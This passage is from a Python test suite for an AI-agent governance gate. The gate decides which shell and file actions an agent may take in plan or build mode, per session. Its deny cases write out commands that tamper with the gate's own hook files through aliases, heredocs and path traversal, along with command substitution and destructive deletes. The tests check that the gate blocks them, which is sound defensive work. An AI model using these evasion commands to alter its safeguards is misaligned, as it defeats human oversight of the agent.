        "max_code": 12000, "sql_max": 4000, "sql_limit_max": 1000,
        "sql_default_limit": 100, "approval_result_max": 40,
        "cmd_digest_max": 120, "error_detail_max": 200, "agents_max_chars": 8000,
        "hook_timeout_ms": 30000, "knowledge_max_range_span": 1000,
    }
    eq(dict(C.LIMITS), expected, "LIMITS 默认表")
    for name, value in expected.items():
        eq(C.limit(name), value, "默认 " + name)
    eq(C.limit("cmd_audit_max", {}), 200, "缺 limits 用默认")
    cfg_path = TMP / C.CONFIG_NAME
    old_cfg = cfg_path.read_text(encoding="utf-8") if cfg_path.is_file() else None
    try:
        overrides = {
            "cmd_audit_max": 5, "reason_audit_max": 7, "reason_hint_max": 9,
            "feedback_cmd_max": 16, "brief_max": 30, "pending_max_open": 2,
            "pending_max_text": 12, "pending_max_target": 6, "mode_max_slots": 3,
            "audit_max_bytes": 1024, "max_code": 20, "sql_max": 10,
            "sql_limit_max": 2, "sql_default_limit": 1, "approval_result_max": 4,
            "cmd_digest_max": 8, "error_detail_max": 12, "agents_max_chars": 40,
            "hook_timeout_ms": 500, "knowledge_max_range_span": 25,
        }
        cfg_path.write_text(json.dumps({"limits": overrides}), encoding="utf-8")
        for name, value in overrides.items():
            eq(C.limit(name), value, "覆盖生效 " + name)
        eq(len(C.redact_cmd("abcdefghij")), 5, "redact_cmd 使用覆盖上限")
        import py_analysis
        if py_analysis._sql_readonly("SELECT " + "1" * 10):
            raise AssertionError("sql_max 覆盖后超长 SQL 应拒绝")
        if not py_analysis._sql_readonly("SELECT 1"):
            raise AssertionError("sql_max 覆盖内只读 SQL 应接受")
        try:
            pending.add_item("todo", "x" * 13)
            raise AssertionError("覆盖后超长 text 应拒绝")
        except ValueError as exc:
            if "实际 13" not in str(exc) or "上限 12" not in str(exc):
                raise AssertionError("pending 超限报错应带实际值与上限：%s" % exc)
        try:
            pending.add_item("todo", "ok", target="x" * 7)
            raise AssertionError("覆盖后超长 target 应拒绝")
        except ValueError as exc:
            if "实际 7" not in str(exc) or "上限 6" not in str(exc):
                raise AssertionError("pending target 报错应带实际值与上限：%s" % exc)
        try:
            sqlite_ro.run_query(str(TMP / "no-such.db"), "SELECT 1", limit=3)
            raise AssertionError("覆盖后超上限 limit 应拒绝")
        except sqlite_ro.ReadOnlyError as exc:
            if "实际 3" not in str(exc) or "1..2" not in str(exc):
                raise AssertionError("sqlite limit 报错应带实际值与上限：%s" % exc)
        too_long_sql = "SELECT " + "1" * 10
        try:
            sqlite_ro.run_query(str(TMP / "no-such.db"), too_long_sql)
            raise AssertionError("覆盖后超长 SQL 应拒绝")
        except sqlite_ro.ReadOnlyError as exc:
            if ("实际 %d" % len(too_long_sql)) not in str(exc) or "上限 10" not in str(exc):
                raise AssertionError("sqlite SQL 报错应带实际值与上限：%s" % exc)
        import py_analysis
        long_code = "x = 1\n" * 20
        eq(py_analysis.readonly_expr(long_code), False, "超长只读表达式拒绝")
        an = py_analysis.analyze_script(long_code)
        reason = an.get("reason", "")
        if ("实际 %d" % len(long_code)) not in reason or "上限 20" not in reason:
            raise AssertionError("py_analysis 超限报错应带实际值与上限：%r" % an)
        fake_brief = TMP / "limits-brief-root"
        exp = fake_brief / ".agov" / "docs" / "export"
        exp.mkdir(parents=True, exist_ok=True)
        (exp / "00-索引.md").write_text(
            "## 待办\n- [T-001](T-001.md) " + "长" * 100 + "\n", encoding="utf-8")
        eq(len(mode._brief_summary(fake_brief)), 30, "brief 按覆盖上限截断")
        row = doctor.host_runtime.observation(
            {"tool_name": "Bash", "session_id": "s", "approval": "abcdef"},
            "PermissionRequest")
        eq(row["runtime"].get("approval_result"), "abcd", "approval_result 按覆盖上限截断")
        eq(row["runtime"].get("approval_len"), 6, "approval_len 记录全量长度")

        cfg_path.write_text(json.dumps({"limits": {
            "cmd_audit_max": 0, "reason_audit_max": -1, "reason_hint_max": "500",
            "feedback_cmd_max": None, "brief_max": True, "pending_max_open": 1.5,
            "pending_max_text": [], "pending_max_target": {}, "mode_max_slots": -9,
            "audit_max_bytes": "2MB", "max_code": 0, "sql_max": -10,
            "sql_limit_max": False, "sql_default_limit": 0.0, "approval_result_max": 12.5,
        }}), encoding="utf-8")
        for name, value in expected.items():
            eq(C.limit(name), value, "非法覆盖回退默认 " + name)
        eq(len(C.redact_cmd("abcdefghij" * 20)), 200, "非法覆盖回退默认截断")
    finally:
        if old_cfg is None:
            if cfg_path.exists():
                cfg_path.unlink()
        else:
            cfg_path.write_text(old_cfg, encoding="utf-8")


@case("44 跨会话授权互不覆盖")
def _():
    C.clear_modes()

    def prompt(msg, session=None, parent=None):
        payload = {"prompt": msg}
        if session is not None:
            payload["session_id"] = session
        if parent is not None:
            payload["parent_session_id"] = parent
        old = sys.stdin
        out = io.StringIO()
        try:
            sys.stdin = io.StringIO(json.dumps(payload))
            with contextlib.redirect_stdout(out):
                mode.cmd_set(argparse.Namespace(
                    msg=None, stdin_json=True, allow_download=False,
                    revoke_download=False))
        finally:
            sys.stdin = old
        return json.loads(out.getvalue().strip())["hookSpecificOutput"]["additionalContext"]

    def decision(session):
        ev = {"tool": "write_file", "tool_input": {"path": "x.txt"},
              "session_id": session}
        return gate.decide(ev)[0:2]

    prompt("改一下文件 do", "sess-a")
    eq(decision("sess-a")[0], C.ALLOW, "A 自己的 do 生效")
    prompt("帮我看看这个", "sess-b")
    eq(decision("sess-a")[0], C.ALLOW, "B 的普通消息不清掉 A 的 build")
    eq(decision("sess-b")[0], C.DENY, "B 不继承 A 的 build")
    eq(decision("sess-b")[1], "R-PLAN-WRITE", "B 规则")
    prompt("继续做 do", "sess-b")
    eq(decision("sess-b")[0], C.ALLOW, "B 自己授权后放行")
    prompt("现在别做了", "sess-a")
    eq(decision("sess-a")[0], C.DENY, "A 自己的新消息重判 plan")
    eq(decision("sess-b")[0], C.ALLOW, "A 重判不影响 B")
    eq(decision("sess-a")[1], "R-PLAN-WRITE", "A 规则")
    # 委托槽（子代理）不按任务文本末词授权，实时跟随父槽（D-065）
    ctx_parent_build = prompt("改一下文件 do", "sess-p")
    eq(decision("sess-p")[0], C.ALLOW, "父会话 do 授权 build")
    ctx_delegated_build = prompt("评审任务 do", "sess-c", parent="sess-p")
    eq(decision("sess-c")[0], C.ALLOW, "子会话继承父 build")
    eq(C.load_mode("sess-c").get("origin"), "delegated", "子槽标 delegated")
    ctx_delegated_plan = prompt("普通子任务", "sess-c2", parent="sess-a")
    eq(decision("sess-c2")[0], C.DENY, "plan 父不因末词 do 授权子")
    eq(decision("sess-c2")[1], "R-PLAN-WRITE", "子会话仍按 plan 判")
    eq(C.load_mode("sess-c2").get("mode"), "plan", "子槽不写 build")
    prompt("评审任务 do", "sess-c3", parent="sess-c2")
    eq(decision("sess-c3")[0], C.DENY, "孙会话链式继承仍 plan")
    ctx_parent_plan = prompt("现在别做了", "sess-p")
    eq(decision("sess-c")[0], C.DENY, "父 plan 后子实时降级")
    ctx_parent_rebuild = prompt("继续做 do", "sess-p")
    eq(decision("sess-c")[0], C.ALLOW, "父恢复 build 后子随之恢复")
    prompt("评审任务", "sess-orphan", parent="sess-none")
    eq(decision("sess-orphan")[0], C.DENY, "父槽缺失 fail-closed plan")
    # 授权范围提醒只在 build 注入一次；委托继承 build 带一次，plan 不带，再来 do 不堆叠
    rem = "本轮授权仅覆盖刚确认的动作/目标/停止条件；追加或改变范围需再确认。"
    eq(rem, mode.SCOPE_REMINDER_BUILD, "授权范围提醒文案")
    for label, ctx in (("build", ctx_parent_build),
                       ("委托继承 build", ctx_delegated_build),
                       ("build 后再来 do", ctx_parent_rebuild)):
        if rem not in ctx or ctx.count(rem) != 1:
            raise AssertionError("%s 上下文应只注入一次授权范围提醒：%s" % (label, ctx))
    for label, ctx in (("plan", ctx_parent_plan),
                       ("委托继承 plan", ctx_delegated_plan),
                       ("plan 渲染", mode.render_context("plan")),
                       ("纯问答 plan 渲染", mode.render_context("plan", change=False, web=False))):
        if rem in ctx:
            raise AssertionError("%s 上下文不应出现授权范围提醒：%s" % (label, ctx))
    # prompt 事件记录触发摘要/首轮摘要字段；mode hook 计时成对且带耗时
    import feedback as FB
    events = FB.load_events()
    mode_hooks = [e for e in events
                  if e.get("kind") == "hook" and e.get("hook") == "mode"]
    starts = [e for e in mode_hooks if e.get("hook_phase") == "start"]
    finishes = [e for e in mode_hooks if e.get("hook_phase") == "finish"]
    if not starts or len(starts) != len(finishes):
        raise AssertionError("mode hook 开始/完成应成对：%r" % mode_hooks[-4:])
    if any(not isinstance(e.get("hook_elapsed_ms"), int) for e in finishes):
        raise AssertionError("mode hook 完成事件缺耗时：%r" % finishes[-1])
    prompts = [e for e in events if e.get("kind") == "prompt"
               and e.get("session") == C.sha12("sess-p")]
    if not prompts:
        raise AssertionError("mode prompt 事件缺 sess-p 记录")
    for e in prompts:
        if not all(k in e for k in ("triggers_injected", "triggers_len", "brief_len")):
            raise AssertionError("mode prompt 事件缺触发/摘要字段：%r" % e)
        if not isinstance(e.get("triggers_injected"), bool) \
                or not isinstance(e.get("triggers_len"), int) \
                or not isinstance(e.get("brief_len"), int):
            raise AssertionError("mode prompt 触发/摘要字段类型异常：%r" % e)
        if e.get("triggers_injected") != bool(e.get("triggers_len")):
            raise AssertionError("triggers_injected 应与 triggers_len 一致：%r" % e)
    last_p = prompts[-1]
    expect_triggers = mode._trigger_summary()
    if (last_p.get("triggers_len") != len(expect_triggers)
            or last_p.get("triggers_injected") != bool(expect_triggers)):
        raise AssertionError("build 提示词触发摘要长度/注入标记异常：%r" % last_p)
    if last_p.get("brief_len") != 0:
        raise AssertionError("非首轮 brief_len 应为 0：%r" % last_p)
    expect_brief = mode._brief_summary()
    if prompts[0].get("brief_len") != len(expect_brief):
        raise AssertionError("首轮 brief_len 应等于摘要长度：%r" % prompts[0])
    plan_prompts = [e for e in prompts if e.get("mode") == "plan"]
    if not any(e.get("triggers_injected") is False and e.get("triggers_len") == 0
               for e in plan_prompts):
        raise AssertionError("纯问答 plan 后续轮不应注入触发摘要：%r" % plan_prompts[-1])
    C.clear_modes()


@case("45 无会话消息不落盘，人工通配通道仍有效")
def _():
    C.clear_modes()
    C.save_mode({"mode": "build", "session_id": "sess-a", "ts": time.time()})

    def prompt(msg, session=None):
        payload = {"prompt": msg}
        if session is not None:
            payload["session_id"] = session
        old = sys.stdin
        try:
            sys.stdin = io.StringIO(json.dumps(payload))
            with contextlib.redirect_stdout(io.StringIO()):
                mode.cmd_set(argparse.Namespace(
                    msg=None, stdin_json=True, allow_download=False,
                    revoke_download=False))
        finally:
            sys.stdin = old

    prompt("随便 do")
    eq(C.load_mode("sess-a").get("mode"), "build", "不覆盖已有会话")
    eq(C.load_mode(C.MANUAL_SESSION), {}, "不写 manual 槽")
    eq(len(C.list_modes()), 1, "槽数量不变")

    with contextlib.redirect_stdout(io.StringIO()):
        mode.cmd_set(argparse.Namespace(msg="人工放行 do", stdin_json=False,
                                        allow_download=False,
                                        revoke_download=False))
    eq(C.load_mode(C.MANUAL_SESSION).get("session_id"), "*", "manual 槽绑定 *")
    ev_c = {"tool": "write_file", "tool_input": {"path": "x.txt"},
            "session_id": "sess-c"}
    eq(gate.decide(ev_c)[0], C.ALLOW, "manual 通配放行新会话")
    prompt("普通消息", "sess-c")
    eq(gate.decide(ev_c)[0], C.DENY, "会话自身新消息覆盖 manual 通配")
    ev_d = {"tool": "write_file", "tool_input": {"path": "x.txt"},
            "session_id": "sess-d"}
    eq(gate.decide(ev_d)[0], C.ALLOW, "其它无槽会话仍受 manual 通配")

    with contextlib.redirect_stdout(io.StringIO()):
        mode.cmd_reset(argparse.Namespace())
    eq(C.list_modes(), [], "reset 清空会话槽")
    eq(C.load_mode(C.MANUAL_SESSION), {}, "reset 清空 manual 槽")


@case("46 会话槽有界清理（上限 100，保留当前与 manual）")
def _():
    C.clear_modes()
    C.save_json(C.mode_path(C.MANUAL_SESSION),
                {"mode": "plan", "session_id": "*", "ts": 1.0})
    for i in range(C.MODE_MAX_SLOTS + 1):
        C.save_mode({"mode": "plan", "session_id": "s-%03d" % i,
                     "ts": float(i + 1)})
    slots = C.list_modes()
    eq(len(slots), C.MODE_MAX_SLOTS, "会话槽不超过上限")
    names = {s.get("session_id") for s in slots}
    eq("s-000" in names, False, "最旧槽被清理")
    eq("s-%03d" % C.MODE_MAX_SLOTS in names, True, "当前槽保留")
    eq(C.load_mode(C.MANUAL_SESSION).get("mode"), "plan", "manual 槽保留")
    eq(C.effective_mode("s-000").get("mode"), "plan", "被清理会话回落 plan")

    stale = C.mode_path("sess-old")
    C.save_json(stale, {"mode": "plan", "session_id": "sess-old", "ts": 1.0})
    old_t = time.time() - (C.MODE_RETENTION_DAYS + 1) * 86400
    os.utime(stale, (old_t, old_t))
    C.save_mode({"mode": "build", "session_id": "sess-new", "ts": time.time()})
    eq(stale.exists(), False, "超过保留期的槽被清理")
    eq(len(C.list_modes()), C.MODE_MAX_SLOTS, "数量仍在上限内")
    eq(C.load_mode("sess-new").get("mode"), "build", "当前写入槽保留")
    C.clear_modes()


@case("47 资料访问默认放行，依赖安装仍需授权")
def _():
    for mode in ("plan", "build"):
        allow = (
            "curl -s http://127.0.0.1:8889/health",
            "curl https://example.com/x",
            'Invoke-WebRequest -Uri "https://example.com/api"',
            "iwr https://example.com/ping",
            "irm https://example.com/json",
        )
        for cmd in allow:
            code, rule, _, _ = gate.decide(
                {"tool": "run_command", "tool_input": {"command": cmd}}, mode=mode)
            eq(code, C.ALLOW, "%s (%s) -> %s" % (cmd, mode, rule))
    # 写盘/上传仍按写操作：plan 拒、build 放行
    for cmd in ("curl -o out.txt https://example.com/x",
                "curl -X POST https://example.com/api"):
        code, rule, _, _ = gate.decide(
            {"tool": "run_command", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s plan -> %s" % (cmd, rule))
        code, rule, _, _ = gate.decide(
            {"tool": "run_command", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "%s build -> %s" % (cmd, rule))
    # 依赖安装/拉取仍默认拒绝（授权后放行由 case 10 覆盖）
    for cmd in ("pip install --index-url http://127.0.0.1:8889/pkg foo",
                "npm install", "git clone https://example.com/x.git"):
        code, rule, _, _ = gate.decide(
            {"tool": "run_command", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, "R-NET-NOAUTH", cmd)


@case("48 proc_guard check --read-only 不写状态且 plan 放行")
def _():
    proc_guard._save([])
    proc_guard.record("python -m http.server", 0)
    before = (C.state_dir() / C.PROCS_NAME).read_text(encoding="utf-8")
    items = proc_guard.pending(save=False)
    after = (C.state_dir() / C.PROCS_NAME).read_text(encoding="utf-8")
    eq(len(items), 1, "仍能列出进程")
    eq(after, before, "不应写回 procs.json")
    proc_guard._save([])
    for cmd, want in (
        ("py -3 .agov/hook/proc_guard.py check --read-only", C.ALLOW),
        ("py -3 .agov/hook/proc_guard.py check", C.DENY),
        ("py -3 .agov/hook/proc_guard.py clear", C.DENY),
    ):
        code, rule, _, _ = gate.decide(
            {"tool": "run_command", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, want, "%s -> %s" % (cmd, rule))


@case("49 受保护路径按目标判定：只读放行，真实写入仍拒")
def _():
    allow = (
        "grep -n .git .gitignore",
        "cat .git/HEAD",
        "Get-ChildItem .git | Select-Object Name",
        "py -3 .agov/hook/doctor.py --stats",
        "py -3 scripts/verify.py --target .; py -3 .agov/hook/doctor.py",
        "diff -rq .agov/hook assets/.agov/hook",
        "cmp .agov/hook/gate.py .agov/hook/gate.py",
    )
    for cmd in allow:
        for m in ("plan", "build"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode=m)
            eq(code, C.ALLOW, "%s (%s) -> %s" % (cmd, m, rule))
    deny = (
        ("echo x > .agov/hook/evil.txt", "R-PROTECTED"),
        ("sed -i s/a/b/ .agov/hook/gate.py", "R-PROTECTED"),
        ("mv .agov/hook/gate.py /tmp/x", "R-PROTECTED"),
        ("py -3 .agov/hook/mode.py set --msg do", "R-STATE-WRITE"),
        ("py -3 -c \"open('.agov/hook/evil.txt','w').write('x')\"", "R-PROTECTED"),
    )
    for cmd, want in deny:
        code, rule, _, hint = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        eq(rule, want, cmd)
        if want == "R-PROTECTED" and ("人工终端" not in hint or "do" not in hint):
            raise AssertionError("R-PROTECTED 提示应含下一步指引与末词授权提醒：%s" % hint)
    # 读受保护源码后把输出写到外部：只读源允许
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "cat .agov/hook/README.md > notes.txt"}},
        mode="build")
    eq(code, C.ALLOW, "只读受保护源码重定向到外部应放行: %s" % rule)
    # Python 内联脚本按实际写目标判定：字符串/注释里的受保护路径不算写入
    heredoc_ok = (
        "py -3 - <<'PY'\n"
        "from pathlib import Path\n"
        "root = Path('.agov/knowledge')\n"
        "pairs = [(b'.agov/hook', b'.agov/hook')]\n"
        "for p in sorted(root.rglob('*')):\n"
        "    if p.is_file():\n"
        "        b = p.read_bytes()\n"
        "        nb = b.replace(pairs[0][0], pairs[0][1])\n"
        "        if nb != b:\n"
        "            p.write_bytes(nb)\n"
        "PY\n")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": heredoc_ok}}, mode="build")
    eq(code, C.ALLOW, "heredoc 只写 .agov/knowledge 且受保护字样仅在替换数据中应放行: %s" % rule)
    heredoc_bad = (
        "py -3 - <<'PY'\n"
        "from pathlib import Path\n"
        "Path('.agov/hook/evil.txt').write_text('x')\n"
        "PY\n")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": heredoc_bad}}, mode="build")
    eq(code, C.DENY, "heredoc 真写受保护路径仍拒")
    eq(rule, "R-PROTECTED", "heredoc 真写规则")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "py -3 -c \"import pathlib; pathlib.Path('.agov/hook/x').write_text('y')\""}},
        mode="build")
    eq(code, C.DENY, "python -c 写受保护路径仍拒")
    eq(rule, "R-PROTECTED", "python -c 写受保护规则")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "py -3 - <<'PY'\nimport os\nos.system('echo .agov/hook')\nPY\n"}},
        mode="build")
    eq(code, C.DENY, "无法解析的脚本写/执行仍走行内扫描")
    eq(rule, "R-PROTECTED", "unknown 回退行内扫描规则")
    # 动态根路径：Path.cwd() 可解析，写 .agov/knowledge 且替换数据含受保护字样应放行
    heredoc_cwd = (
        "py -3 - <<'PY'\n"
        "from pathlib import Path\n"
        "root = Path.cwd()\n"
        "pairs = [(b'.agov/hook', b'.agov/hook')]\n"
        "for p in sorted((root / '.agov/knowledge').rglob('*')):\n"
        "    if p.is_file():\n"
        "        b = p.read_bytes()\n"
        "        nb = b.replace(pairs[0][0], pairs[0][1])\n"
        "        if nb != b:\n"
        "            p.write_bytes(nb)\n"
        "PY\n")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": heredoc_cwd}}, mode="build")
    eq(code, C.ALLOW, "Path.cwd() 动态根写 .agov/knowledge 且替换数据含受保护字样应放行: %s" % rule)
    # 未知动态根（Path(__file__)）+ 仅注释/替换数据含受保护字样：sink 级判定放行
    heredoc_dyn_ok = (
        "py -3 - <<'PY'\n"
        "from pathlib import Path\n"
        "# 说明：替换数据里提到 .agov/hook，但实际只写 notes.txt\n"
        "base = Path(__file__).resolve().parent\n"
        "target = base / 'notes.txt'\n"
        "pairs = [(b'.agov/hook', b'.agov/hook')]\n"
        "target.write_text('x')\n"
        "PY\n")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": heredoc_dyn_ok}}, mode="build")
    eq(code, C.ALLOW, "未知动态根但 sink 不含受保护路径应放行: %s" % rule)
    # 未知动态根 + 写目标含受保护字面量：仍拒
    heredoc_dyn_bad = (
        "py -3 - <<'PY'\n"
        "from pathlib import Path\n"
        "base = Path(__file__).resolve().parent\n"
        "(base / '.agov/hook/evil.txt').write_text('x')\n"
        "PY\n")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": heredoc_dyn_bad}}, mode="build")
    eq(code, C.DENY, "未知动态根拼受保护字面量仍拒")
    eq(rule, "R-PROTECTED", "未知动态根规则")
    # 变量别名把受保护路径带进 sink：仍拒
    heredoc_alias_bad = (
        "py -3 - <<'PY'\n"
        "from pathlib import Path\n"
        "p = '.agov/hook'\n"
        "base = Path(__file__).resolve().parent\n"
        "(base / p / 'evil.txt').write_text('x')\n"
        "PY\n")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": heredoc_alias_bad}}, mode="build")
    eq(code, C.DENY, "变量别名把受保护路径带进写目标仍拒")
    eq(rule, "R-PROTECTED", "变量别名规则")
    # 通配根覆盖受保护目录（Path('.')）：仍拒
    heredoc_root_bad = (
        "py -3 - <<'PY'\n"
        "from pathlib import Path\n"
        "for p in sorted(Path('.').rglob('*')):\n"
        "    if p.is_file():\n"
        "        p.write_text('x')\n"
        "PY\n")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": heredoc_root_bad}}, mode="build")
    eq(code, C.DENY, "通配根覆盖受保护目录仍拒")
    eq(rule, "R-PROTECTED", "通配根规则")


@case("50 任意执行在 plan 拒绝且提示设计原因，command 替换仍拒")
def _():
    # python -c 严格只读白名单：纯读 JSON/文本表达式放行
    read_ok = (
        'py -3 -c "print(1)"',
        'py -3 -c "import json; d=json.load(open(\'assets/tile/fx.json\',encoding=\'utf-8\')); '
        'print([(c.get(\'id\'),c.get(\'name\'),[a.get(\'name\') for a in c.get(\'actions\',[])]) '
        'for c in d.get(\'definition\',[])])"',
        'py -3 -c "from pathlib import Path; print(Path(\'README.md\').read_text(encoding=\'utf-8\')[:20])"',
        'py -3 -c "import json; print(json.dumps({\'a\': 1}, ensure_ascii=False))"',
        'py -3 -c "print(\'.agov/hook\')"',
        'py -3 -c "import subprocess; print(subprocess.run([\'git\', \'status\'], capture_output=True, text=True).stdout)"',
        'py -3 -c "import subprocess; print(subprocess.check_output([\'ls\', \'-la\'], text=True))"',
        'py -3 -c "from subprocess import run; run([\'git\', \'status\'], check=True)"',
        'py -3 -c "import sqlite3; c=sqlite3.connect(\'file:.agov/docs/docs.db?mode=ro\', uri=True); print(c.execute(\'select count(*) from doc\').fetchone())"',
        'py -3 -c "from sqlite3 import connect; conn=connect(\'file:x.db?mode=ro&cache=shared\', uri=True); cur=conn.execute(\'WITH t AS (SELECT 1) SELECT * FROM t\'); print(cur.fetchall())"',
    )
    for cmd in read_ok:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    # 未命中白名单或含写/执行/动态属性：维持 exec 拒绝并说明设计原因
    write_bad = (
        'py -3 -c "import os; os.system(\'echo x\')"',
        'py -3 -c "import subprocess; subprocess.run([\'x\'])"',
        'py -3 -c "import shutil; shutil.rmtree(\'x\')"',
        'py -3 -c "open(\'x.txt\',\'w\').write(\'x\')"',
        'py -3 -c "open(\'x.txt\',\'r+\')"',
        'py -3 -c "import json; json.dump({}, open(\'x.json\',\'w\'))"',
        'py -3 -c "import pathlib; pathlib.Path(\'x\').write_text(\'y\')"',
        'py -3 -c "import sqlite3; sqlite3.connect(\'local/config.db\')"',
        'py -3 -c "getattr(1, \'__class__\')"',
        'py -3 -c "__import__(\'os\')"',
        'py -3 -c "x = open; x(\'a.txt\', \'w\')"',
        'py -3 -c "def f():\\n    pass\\nf()"',
        'node -e "console.log(1)"',
        'py -3 -c "import subprocess; subprocess.run([\'git\', \'commit\', \'-m\', \'x\'])"',
        'py -3 -c "import subprocess; subprocess.run([\'git\', \'status\'], shell=True)"',
        'py -3 -c "import subprocess; cmd=[\'git\', \'status\']; subprocess.run(cmd)"',
        'py -3 -c "import subprocess; subprocess.run([\'python\', \'-c\', \'print(1)\'])"',
        'py -3 -c "import subprocess; subprocess.getoutput(\'git status\')"',
        'py -3 -c "import sqlite3; c=sqlite3.connect(\'file:x.db?mode=rw\', uri=True)"',
        'py -3 -c "import sqlite3; c=sqlite3.connect(\'file:x.db?mode=ro\')"',
        'py -3 -c "import sqlite3; c=sqlite3.connect(\'file:x.db?mode=ro\', uri=True); c.execute(\'DELETE FROM t\')"',
        'py -3 -c "import sqlite3; c=sqlite3.connect(\'file:x.db?mode=ro\', uri=True); c.execute(\'SELECT 1; DROP TABLE t\')"',
        'py -3 -c "import sqlite3; c=sqlite3.connect(\'file:x.db?mode=ro\', uri=True); c.execute(\'PRAGMA journal_mode=WAL\')"',
    )
    for cmd in write_bad:
        code, rule, _, hint = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, cmd)
        eq(rule, "R-PLAN-SHELL", cmd)
        if "设计拒绝" not in hint:
            raise AssertionError("提示应说明设计拒绝：%s" % hint)
    code, rule, _, hint = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": 'py -3 -c "import sqlite3; sqlite3.connect(\'local/config.db\')"'}},
        mode="plan")
    if "sqlite_ro.py" not in hint or "--db" not in hint:
        raise AssertionError("python -c sqlite3 应提示 sqlite_ro.py 用法：%s" % hint)
    # awk 保守只读：简单程序放行，写/管道/system 拒绝
    for cmd in ("awk '{print $1}' file.txt", "awk -F, '{if ($1 > 5) print $2}' f.csv",
                "awk -e '{print $1}' -e '{print $2}' f.txt",
                "awk -- '{print $1}' f.txt", "awk --source '{print $1}' f.txt"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    for cmd in ("awk -i inplace '{print}' f.txt", "awk 'BEGIN{system(\"x\")}' f.txt",
                "awk '{print $1 > \"out\"}' f.txt", "awk '{print $1 | \"sh\"}' f.txt",
                "awk -f prog.awk f.txt",
                "awk -e '{print $1}' -e 'BEGIN{system(\"x\")}' f.txt",
                "awk -e '{print > \"out\"}' f.txt",
                "awk -l ext '{print}' f.txt", "awk --load=ext '{print}' f.txt",
                "awk -x '{print}' f.txt", "awk -e"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "awk -i inplace '{print}' f.txt"}},
        mode="build")
    eq(code, C.ALLOW, "awk -i inplace 在 build 按普通写放行: %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "awk -i inplace '{print}' .agov/hook/x"}},
        mode="build")
    eq(code, C.DENY, "awk -i inplace 写受保护路径仍拒")
    eq(rule, "R-PROTECTED", "awk 写受保护路径规则")
    # ai_doc.py 未加 --read-only 被拒时提示具体只读形式（含 check）
    with patch.object(E, "_docs_db_present", return_value=False):
        code, rule, _, hint = gate.decide(
            {"tool": "RunCommand",
             "tool_input": {"command": "py -3 .agov/docs/ai_doc.py check"}},
            mode="plan")
        eq(code, C.DENY, "docs.db 缺失时 ai_doc check 仍拒")
        if "--read-only check" not in hint:
            raise AssertionError("ai_doc check 提示应给出 --read-only check：%s" % hint)
    code, rule, _, hint = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "py -3 .agov/docs/ai_doc.py search 待办"}},
        mode="plan")
    eq(code, C.DENY, "ai_doc search")
    if "--read-only" not in hint:
        raise AssertionError("提示应给出 --read-only 形式：%s" % hint)
    for cmd in ("ls $(whoami)", "cat x `echo y`"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, cmd)


@case("51 删除按分段与显式目标判定：复合命令不误伤，多文件点名允许")
def _():
    allow = (
        "rm a.pyc 2>/dev/null; ls build/art-tools",
        "rm -f a.pyc b.pyc",
        "Remove-Item -Path a.pyc,b.pyc",
    )
    for cmd in allow:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    deny = (
        ("rm *.pyc", "R-FS-WILDCARD"),
        ("rm -rf build", "R-FS-RECURSIVE"),
        ("Remove-Item -Recurse -Force logs", "R-FS-RECURSIVE"),
        ("del /s /q logs", "R-FS-RECURSIVE"),
        ("rm .agov/hook/gate.py", "R-PROTECTED"),
        ("rm -rf build/../.agov/hook", "R-PROTECTED"),
    )
    for cmd, want in deny:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, cmd)
        eq(rule, want, cmd)
    allow_build = (
        "rm -rf build/**",
        "rm -rf build/out",
        "rmdir build/sub",
    )
    for cmd in allow_build:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "build 白名单删除应放行：%s -> %s" % (cmd, rule))


@case("52 audit 记录命令摘要与会话指纹")
def _():
    audit_file = C.state_dir() / C.AUDIT_NAME
    if audit_file.exists():
        audit_file.unlink()
    subprocess.run([sys.executable, str(HERE / "gate.py")],
                   input='{"tool":"Shell","tool_input":{"command":"git status"},"session_id":"sess-cmd"}',
                   capture_output=True, text=True,
                   env=dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP), AGENT_GOVERNANCE_HOST="1"))
